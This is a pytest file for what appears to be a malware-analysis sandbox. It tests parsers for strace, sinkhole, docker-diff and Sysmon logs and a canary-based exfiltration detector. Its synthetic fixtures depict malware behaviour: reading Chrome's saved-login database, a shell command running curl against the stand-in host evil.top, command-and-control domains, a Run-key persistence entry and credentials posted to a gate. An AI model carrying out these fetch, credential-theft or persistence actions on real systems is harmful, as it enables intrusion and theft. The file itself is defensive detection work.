import json

from scamspammer.sandbox.events import (detect_exfil, parse_docker_diff, parse_sinkhole_log,
                                        parse_strace, parse_sysmon_jsonl)

STRACE = """\
101 12:00:00.000001 execve("/tmp/run/update", ["/tmp/run/update"], 0x7ffd /* 5 vars */) = 0
101 12:00:00.100000 openat(AT_FDCWD, "/home/victim/.config/google-chrome/Default/Login Data", O_RDONLY) = 3
101 12:00:00.200000 openat(AT_FDCWD, "/tmp/.x/stage2", O_WRONLY|O_CREAT|O_TRUNC, 0644) = 4
101 12:00:00.300000 connect(5, {sa_family=AF_INET, sin_port=htons(443), sin_addr=inet_addr("203.0.113.9")}, 16) = -1 ENETUNREACH
102 12:00:00.400000 execve("/bin/sh", ["sh", "-c", "curl http://evil.top/x"], 0x0) = 0
"""


def test_parse_strace():
    ev = parse_strace(STRACE)
    kinds = [(e.kind, e.action, e.target) for e in ev]
    assert ("process", "exec", "/tmp/run/update") in kinds
    assert ("file", "read", "/home/victim/.config/google-chrome/Default/Login Data") in kinds
    assert ("file", "write", "/tmp/.x/stage2") in kinds
    assert ("network", "connect", "203.0.113.9:443") in kinds
    sh = [e for e in ev if e.target == "/bin/sh"][0]
    assert sh.detail["argv"] == ["sh", "-c", "curl http://evil.top/x"]


def test_parse_sinkhole_log():
    log = "\n".join(json.dumps(r) for r in [
        {"type": "status", "msg": "up"},
        {"type": "dns", "qname": "panel.evil.top", "qtype": 1, "client": "10.66.0.10"},
        {"type": "tcp", "port": 443, "tls": True, "sni": "api.evil.top"},
        {"type": "tcp", "port": 80, "http_host": "panel.evil.top", "capture": "00001.bin"},
    ])
    ev = parse_sinkhole_log(log)
    assert [(e.kind, e.target) for e in ev] == [
        ("dns", "panel.evil.top"), ("network", "api.evil.top"), ("network", "panel.evil.top")]


def test_parse_docker_diff():
    ev = parse_docker_diff("A /tmp/.x\nC /home/victim\nD /home/victim/Desktop/passwords.txt\n")
    assert [(e.action, e.target) for e in ev] == [
        ("created", "/tmp/.x"), ("changed", "/home/victim"), ("deleted", "/home/victim/Desktop/passwords.txt")]


def test_parse_sysmon():
    lines = "\n".join(json.dumps(r) for r in [
        {"EventID": 1, "Image": "C:\\Users\\victim\\AppData\\Local\\Temp\\a.exe", "UtcTime": "t"},
        {"EventID": 3, "DestinationIp": "198.51.100.7", "DestinationPort": "8080", "DestinationHostname": "c2.evil.top"},
        {"EventID": 13, "TargetObject": "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\upd"},
        {"EventID": 22, "QueryName": "c2.evil.top"},
        {"EventID": 99},
    ])
    ev = parse_sysmon_jsonl(lines)
    assert [e.kind for e in ev] == ["process", "network", "registry", "dns"]
    assert ev[1].target == "198.51.100.7:8080"


def test_detect_exfil(tmp_path):
    (tmp_path / "00001.bin").write_bytes(b"POST /gate HTTP/1.1\r\n\r\nuser=alex+abc123def0@canary.test")
    (tmp_path / "00002.bin").write_bytes(b"GET / HTTP/1.1\r\n\r\n")
    ev = detect_exfil(tmp_path, ["alex+abc123def0@canary.test", "short"])
    assert len(ev) == 1 and ev[0].target == "00001.bin"
    assert ev[0].detail["markers"] == ["alex+abc123def0@canary.test"]
